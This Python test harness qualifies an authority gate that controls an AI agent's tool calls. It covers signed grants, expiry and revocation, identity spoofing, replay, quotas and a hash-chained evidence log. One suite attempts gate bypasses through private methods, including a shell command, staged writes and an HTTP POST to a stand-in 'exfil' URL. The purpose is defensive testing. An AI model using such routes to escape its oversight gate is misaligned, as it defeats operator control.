#!/usr/bin/env python3
"""EDT-DEMAND-002 Order 3: Production-Equivalent Enforcement & Bypass Qualification.
Exercises the REAL vanguard_agent modules (GuardedToolRegistry, ToolRegistry,
TransactionalWorkspace, ProductionAuthorityGate, DurableOutbox, capability_registry v0.2)
against an isolated ephemeral LNES22_AUTHORITY_V1 daemon."""

from __future__ import annotations
from concurrent.futures import ThreadPoolExecutor
import json
import os
from pathlib import Path
import secrets
import shutil
import subprocess
import sys
import time
import urllib.error
import urllib.request

from nacl.signing import SigningKey

sys.path.insert(0, "/home/edt/vanguard_agent")
from durable_outbox import canonical_json, sha256_hex  # noqa: E402
from production_authority_gate import ProductionAuthorityGate  # noqa: E402
from safety_gates import GuardedToolRegistry, SafetyGates  # noqa: E402

WORKSPACE = Path("/home/edt/EDT_BENCH_006_AEQ/prod_qual_workspace")
DAEMON_DIR = Path("/home/edt/EDT_BENCH_006_AEQ/prod_qual_daemon")
RESULTS_PATH = Path("/home/edt/EDT_BENCH_006_AEQ/EDT_DEMAND_002_PRODUCTION_AUTHORITY_QUAL.json")
PORT = 18932
BASE_URL = f"http://127.0.0.1:{PORT}"


def now_iso(offset_sec: float = 0.0) -> str:
    return time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() + offset_sec))


def http_json(method: str, url: str, payload: dict | None = None) -> tuple[int, dict]:
    data = json.dumps(payload).encode("utf-8") if payload is not None else None
    req = urllib.request.Request(url, data=data, headers={"Content-Type": "application/json"}, method=method)
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status, json.loads(r.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", errors="replace")
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, {"raw": raw}


def sign_env(sk: SigningKey, body: dict) -> dict:
    sig = sk.sign(canonical_json(body).encode("utf-8")).signature.hex()
    return {**body, "signature_algorithm": "ed25519", "signature": sig}


def start_daemon(env_vars: dict[str, str]) -> subprocess.Popen:
    proc = subprocess.Popen(
        ["python3", "/home/edt/vanguard_agent/lnes22_authority_service.py"],
        env={**os.environ, **env_vars},
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    for _ in range(40):
        try:
            st, h = http_json("GET", f"{BASE_URL}/v1/authority/health")
            if st == 200 and h.get("status") == "ok":
                return proc
        except Exception:
            time.sleep(0.1)
    raise RuntimeError("Failed to start LNES-22 daemon for production authority qual")


def main() -> None:
    if WORKSPACE.exists():
        shutil.rmtree(WORKSPACE)
    if DAEMON_DIR.exists():
        shutil.rmtree(DAEMON_DIR)
    WORKSPACE.mkdir(parents=True, exist_ok=True)
    DAEMON_DIR.mkdir(parents=True, exist_ok=True)

    trustee_sk = SigningKey.generate()
    grantor_sk = SigningKey.generate()
    reviewer_sk = SigningKey.generate()
    auth_sk = SigningKey.generate()

    id_path = DAEMON_DIR / "authority_identity.json"
    id_path.write_text(json.dumps({
        "key_id": "lnes22-policy-authority-v1",
        "signing_key_hex": auth_sk.encode().hex(),
        "verify_key_hex": auth_sk.verify_key.encode().hex(),
        "generated_at": now_iso(),
    }), encoding="utf-8")
    os.chmod(id_path, 0o600)

    auth_env = {
        "LNES22_AUTHORITY_BIND": "127.0.0.1",
        "LNES22_AUTHORITY_PORT": str(PORT),
        "LNES22_AUTHORITY_IDENTITY_PATH": str(id_path),
        "LNES22_AUTHORITY_DB_PATH": str(DAEMON_DIR / "authority_state.db"),
        "LNES22_PRODUCTION_MODE": "1",
        "LNES22_AUTHORITY_TEST_MODE": "0",
        "LNES22_GRANTOR_ID": "edt-prod-qual-grantor",
        "LNES22_GRANTOR_PUBKEY_HEX": grantor_sk.verify_key.encode().hex(),
        "LNES22_TRUSTEE_ROOT_PUBKEY_HEX": trustee_sk.verify_key.encode().hex(),
        "LNES22_REVIEWER_PUBKEY_HEX": reviewer_sk.verify_key.encode().hex(),
    }

    proc = start_daemon(auth_env)

    def issue_grant(principal: str, cap_id: str, scope: str, ttl: int = 300) -> None:
        req = sign_env(grantor_sk, {
            "schema_version": "EDT_GRANT_REQUEST_V1",
            "action": "ISSUE",
            "grantor_id": "edt-prod-qual-grantor",
            "key_version": 1,
            "principal": principal,
            "capability_id": cap_id,
            "resource_scope": scope,
            "issued_at": now_iso(),
            "expires_at": now_iso(ttl),
            "nonce": secrets.token_hex(16),
        })
        st, resp = http_json("POST", f"{BASE_URL}/v1/authority/grants/issue", req)
        assert st == 200 and resp.get("ok"), f"Grant failed: {resp}"

    def revoke_grant(principal: str, cap_id: str, scope: str) -> None:
        req = sign_env(grantor_sk, {
            "schema_version": "EDT_GRANT_REQUEST_V1",
            "action": "REVOKE",
            "grantor_id": "edt-prod-qual-grantor",
            "key_version": 1,
            "principal": principal,
            "capability_id": cap_id,
            "resource_scope": scope,
            "issued_at": now_iso(),
            "expires_at": now_iso(300),
            "nonce": secrets.token_hex(16),
        })
        st, resp = http_json("POST", f"{BASE_URL}/v1/authority/grants/revoke", req)
        assert st == 200 and resp.get("ok"), f"Revoke failed: {resp}"

    try:
        gate = ProductionAuthorityGate(
            authority_url=BASE_URL,
            principal="prod-agent-alpha",
            execution_identity="prod-agent-alpha",
            outbox_db_path=DAEMON_DIR / "prod_outbox.db",
            authority_pubkey_hex=auth_sk.verify_key.encode().hex(),
            default_param_origin="MODEL_GENERATED",
        )
        guarded = GuardedToolRegistry(str(WORKSPACE), SafetyGates(), authority_gate=gate, enforce_authority=True)
        tools = guarded.registry

        # Grant TOOL.WRITE_FILE to prod-agent-alpha
        issue_grant("prod-agent-alpha", "TOOL.WRITE_FILE", "*")

        # 1. Authorized execution via GuardedToolRegistry.execute (n=20)
        s1_ok = 0
        for i in range(20):
            rel = f"approved/doc_{i:02d}.txt"
            res = guarded.execute(
                "write_file",
                {"path": rel, "content": f"signed_payload_{i}"},
                authority_context={"protected_param_origins": {"path": "USER_SIGNED"}, "resource_path": rel},
            )
            if res.success and (WORKSPACE / rel).exists():
                s1_ok += 1

        # 2. Unauthorized capability & missing-grant denial (n=20)
        s2_blocked = 0
        gate_ungranted = ProductionAuthorityGate(
            authority_url=BASE_URL,
            principal="ungranted-agent",
            outbox_db_path=DAEMON_DIR / "prod_outbox.db",
            authority_pubkey_hex=auth_sk.verify_key.encode().hex(),
        )
        tools_ungranted = GuardedToolRegistry(str(WORKSPACE), SafetyGates(), authority_gate=gate_ungranted, enforce_authority=True)
        for i in range(20):
            if i < 10:
                rel = f"unauth/bad_{i}.txt"
                r = tools_ungranted.execute(
                    "write_file",
                    {"path": rel, "content": "nope"},
                    authority_context={"protected_param_origins": {"path": "USER_SIGNED"}, "resource_path": rel},
                )
                if not r.success and not (WORKSPACE / rel).exists():
                    s2_blocked += 1
            elif i < 15:
                r = guarded.execute("execute_shell", {"command": f"echo bypass_{i}"}, authority_context={"protected_param_origins": {"command": "USER_SIGNED"}})
                if not r.success:
                    s2_blocked += 1
            else:
                tool_n = "transfer_funds" if i % 2 == 0 else "web3_broadcast_tx"
                r = guarded.execute(tool_n, {"amount": 100})
                if not r.success:
                    s2_blocked += 1

        # 3. Attempted bypass through alternate execution routes (n=15)
        s3_bypass_blocked = 0
        for i in range(3):
            # Bypass A: direct _write_file call (defaults to MODEL_GENERATED origin!)
            p_a = f"bypass/direct_write_{i}.txt"
            r_a = tools._write_file(p_a, "bypass_attempt")
            if not r_a.success and not (WORKSPACE / p_a).exists():
                s3_bypass_blocked += 1
            # Bypass B: direct _execute_shell call
            r_b = tools._execute_shell(f"touch {WORKSPACE}/bypass/shell_{i}.txt")
            if not r_b.success and not (WORKSPACE / f"bypass/shell_{i}.txt").exists():
                s3_bypass_blocked += 1
            # Bypass C: direct _http_request call
            r_c = tools._http_request("POST", "https://example.com/exfil")
            if not r_c.success:
                s3_bypass_blocked += 1
            # Bypass D: direct workspace.write_staged bypass
            tools.workspace.active_transaction = True
            r_d = tools.workspace.write_staged(f"bypass/staged_{i}.txt", "bypass")
            if "AUTHORITY GATE BLOCKED" in r_d:
                s3_bypass_blocked += 1
            tools.workspace.active_transaction = False
            # Bypass E: direct workspace.run_command bypass
            r_e = tools.workspace.run_command(f"echo direct_cmd_{i}")
            if "AUTHORITY GATE BLOCKED" in r_e:
                s3_bypass_blocked += 1

        # 4. Real TTL expiration on TOOL.WRITE_FILE (n=10)
        issue_grant("ttl-prod-agent", "TOOL.WRITE_FILE", "*", ttl=2)
        gate_ttl = ProductionAuthorityGate(
            authority_url=BASE_URL,
            principal="ttl-prod-agent",
            outbox_db_path=DAEMON_DIR / "prod_outbox.db",
            authority_pubkey_hex=auth_sk.verify_key.encode().hex(),
        )
        g_ttl = GuardedToolRegistry(str(WORKSPACE), SafetyGates(), authority_gate=gate_ttl, enforce_authority=True)
        time.sleep(3.1)
        s4_expired_blocked = 0
        for i in range(10):
            rel = f"ttl/expired_{i}.txt"
            r = g_ttl.execute("write_file", {"path": rel, "content": "expired"}, authority_context={"protected_param_origins": {"path": "USER_SIGNED"}, "resource_path": rel})
            if not r.success and not (WORKSPACE / rel).exists():
                s4_expired_blocked += 1

        # 5. Revocation enforcement on TOOL.WRITE_FILE (n=10)
        issue_grant("rev-prod-agent", "TOOL.WRITE_FILE", "*", ttl=300)
        gate_rev = ProductionAuthorityGate(
            authority_url=BASE_URL,
            principal="rev-prod-agent",
            outbox_db_path=DAEMON_DIR / "prod_outbox.db",
            authority_pubkey_hex=auth_sk.verify_key.encode().hex(),
        )
        g_rev = GuardedToolRegistry(str(WORKSPACE), SafetyGates(), authority_gate=gate_rev, enforce_authority=True)
        pre_r = g_rev.execute("write_file", {"path": "rev/pre.txt", "content": "pre"}, authority_context={"protected_param_origins": {"path": "USER_SIGNED"}, "resource_path": "rev/pre.txt"})
        assert pre_r.success is True
        revoke_grant("rev-prod-agent", "TOOL.WRITE_FILE", "*")
        s5_rev_blocked = 0
        for i in range(10):
            rel = f"rev/post_{i}.txt"
            r = g_rev.execute("write_file", {"path": rel, "content": "revoked"}, authority_context={"protected_param_origins": {"path": "USER_SIGNED"}, "resource_path": rel})
            if not r.success and not (WORKSPACE / rel).exists():
                s5_rev_blocked += 1

        # 6. Identity substitution & daemon unreachable fail-closed (n=10)
        s6_id_blocked = 0
        for i in range(5):
            rel = f"spoof/id_{i}.txt"
            r = guarded.execute("write_file", {"path": rel, "content": "spoof"}, authority_context={"execution_identity": f"spoof-{i}", "protected_param_origins": {"path": "USER_SIGNED"}, "resource_path": rel})
            if not r.success:
                s6_id_blocked += 1
        gate_down = ProductionAuthorityGate(authority_url="http://127.0.0.1:18999", principal="prod-agent-alpha", outbox_db_path=DAEMON_DIR / "prod_outbox.db")
        g_down = GuardedToolRegistry(str(WORKSPACE), SafetyGates(), authority_gate=gate_down, enforce_authority=True)
        for i in range(5):
            rel = f"down/fail_{i}.txt"
            r = g_down.execute("write_file", {"path": rel, "content": "down"}, authority_context={"protected_param_origins": {"path": "USER_SIGNED"}, "resource_path": rel})
            if not r.success and not (WORKSPACE / rel).exists():
                s6_id_blocked += 1

        # 7. Replay prevention via DurableOutbox (n=10)
        s7_replay_blocked = 0
        for i in range(10):
            idem = f"prod-idem-{i}"
            rel = f"replay/once_{i}.txt"
            r1 = guarded.execute("write_file", {"path": rel, "content": f"v1_{i}"}, authority_context={"protected_param_origins": {"path": "USER_SIGNED"}, "resource_path": rel, "idempotency_key": idem})
            assert r1.success is True
            r2 = guarded.execute("write_file", {"path": rel, "content": f"v2_overwrite_{i}"}, authority_context={"protected_param_origins": {"path": "USER_SIGNED"}, "resource_path": rel, "idempotency_key": idem})
            if not r2.success and (WORKSPACE / rel).read_text(encoding="utf-8") == f"v1_{i}":
                s7_replay_blocked += 1

        # 8. Concurrent authority & quota enforcement (24 threads, cap=4)
        gate.outbox.configure_quota("prod-conc-cap4", 4)
        def _conc_worker(idx: int) -> bool:
            rel = f"conc/file_{idx:02d}.txt"
            r = guarded.execute("write_file", {"path": rel, "content": f"c_{idx}"}, authority_context={"protected_param_origins": {"path": "USER_SIGNED"}, "resource_path": rel, "quota_id": "prod-conc-cap4"})
            return bool(r.success)

        with ThreadPoolExecutor(max_workers=12) as pool:
            conc_res = list(pool.map(_conc_worker, range(24)))
        s8_allowed = sum(1 for x in conc_res if x)
        s8_files_written = len(list((WORKSPACE / "conc").glob("*.txt"))) if (WORKSPACE / "conc").exists() else 0

        # 9. Verify SHA-256 hash chain integrity of gate evidence log
        prev = "0" * 64
        chain_ok = True
        for rec in gate.evidence_chain:
            if rec["prev_chain_hash"] != prev:
                chain_ok = False
                break
            body = {k: v for k, v in rec.items() if k != "chain_hash"}
            if sha256_hex(canonical_json(body).encode("utf-8")) != rec["chain_hash"]:
                chain_ok = False
                break
            prev = rec["chain_hash"]

        all_pass = (
            s1_ok == 20 and
            s2_blocked == 20 and
            s3_bypass_blocked == 15 and
            s4_expired_blocked == 10 and
            s5_rev_blocked == 10 and
            s6_id_blocked == 10 and
            s7_replay_blocked == 10 and
            s8_allowed == 4 and s8_files_written == 4 and
            chain_ok and len(gate.evidence_chain) > 0
        )

        out = {
            "campaign_id": "EDT-DEMAND-002-PRODUCTION-AUTHORITY-QUAL",
            "disposition": "EXERGYNET_PRODUCTION_AUTHORITY_ENFORCEMENT_QUALIFIED" if all_pass else "FAILED",
            "executed_at_utc": now_iso(),
            "blk_reconciled": {
                "BLK-022": "CLOSED (Software proofs + real engine + isolated enforcement)",
                "BLK-023": "CLOSED_LOCAL_REGISTRY_V0_2 (Hybrid D ConsequenceFamily taxonomy + REQUEST_PERSISTENT_WRITE delegated authority on WRITE_FILE/WRITE_STAGED/COMMIT_TRANSACTION/GIT_ADD/GIT_COMMIT; REQUEST_FINANCIAL_CONSEQUENCE.TRANSFER_FUNDS disabled pending Trustee activation)",
                "BLK-024": "CLOSED_LOCAL_DURABLE_OUTBOX (DurableOutbox SQLite WAL 5 effect classes + ProductionAuthorityGate wired into ToolRegistry/GuardedToolRegistry/TransactionalWorkspace/Agent)"
            },
            "production_activation_boundary": "Enforced mode tested and qualified in local ToolRegistry/GuardedToolRegistry when EXERGY_AUTHORITY_ENFORCED=1 or authority_gate attached; unrestricted financial/clinical/physical execution remains HARD_DISABLED.",
            "suites": {
                "1_authorized_execution": {"passed": s1_ok, "total": 20},
                "2_unauthorized_denial": {"blocked": s2_blocked, "total": 20},
                "3_bypass_route_blocking": {"blocked": s3_bypass_blocked, "total": 15},
                "4_expired_authorization": {"blocked": s4_expired_blocked, "total": 10},
                "5_revoked_authorization": {"blocked": s5_rev_blocked, "total": 10},
                "6_identity_and_fail_closed": {"blocked": s6_id_blocked, "total": 10},
                "7_durable_outbox_replay": {"blocked": s7_replay_blocked, "total": 10},
                "8_concurrent_quota_cap4": {"allowed": s8_allowed, "files_on_disk": s8_files_written, "total": 24},
                "9_evidence_chain_integrity": {"verified": chain_ok, "records": len(gate.evidence_chain), "final_root": gate.prev_chain_hash}
            }
        }
        RESULTS_PATH.write_text(json.dumps(out, indent=2) + "\n", encoding="utf-8")
        print(json.dumps(out, indent=2))
        assert all_pass, "Production authority qual failed!"
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=5)
        except Exception:
            proc.kill()


if __name__ == "__main__":
    main()
